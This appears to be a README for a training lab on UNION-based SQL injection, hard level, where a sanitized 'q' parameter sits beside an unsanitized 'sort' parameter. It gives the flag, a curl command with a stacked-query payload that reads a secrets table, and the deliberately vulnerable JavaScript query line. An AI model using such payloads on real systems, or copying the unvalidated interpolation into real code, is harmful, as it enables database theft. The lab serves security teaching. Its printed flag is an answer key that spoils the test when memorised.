# SQL Injection (UNION-based) — Hard

**Category:** 06-injection
**Flag:** `FLAG{sqli_union_hard_ok}`

## Objective

`q` is thoroughly sanitized now — case-insensitive, comments stripped,
whitespace collapsed before checking. A second parameter, added later
for a "sort results" feature, was never sanitized at all.

## Run

```bash
./run.sh   # port 14003
```

## Curl

```bash
curl -s -G http://localhost:14003/api/products/search \
  --data-urlencode "q=Widget" \
  --data-urlencode "sort=id; SELECT secret as name, 0 as id, 0 as price FROM secrets --"
```

## The Bug

```js
const sort = String(req.query.sort || 'id');   // 🚨 no validation at all
const query = `SELECT id, name, price FROM products WHERE name LIKE '%${q}%' ORDER BY ${sort}`;
```

`q` is hardened against every UNION trick. `sort` has no filter
whatsoever — and a semicolon there starts a completely separate SQL
statement, which sqlite (via sql.js) executes right alongside the
first. No UNION keyword needed at all when you can just end the
query and start a new one.
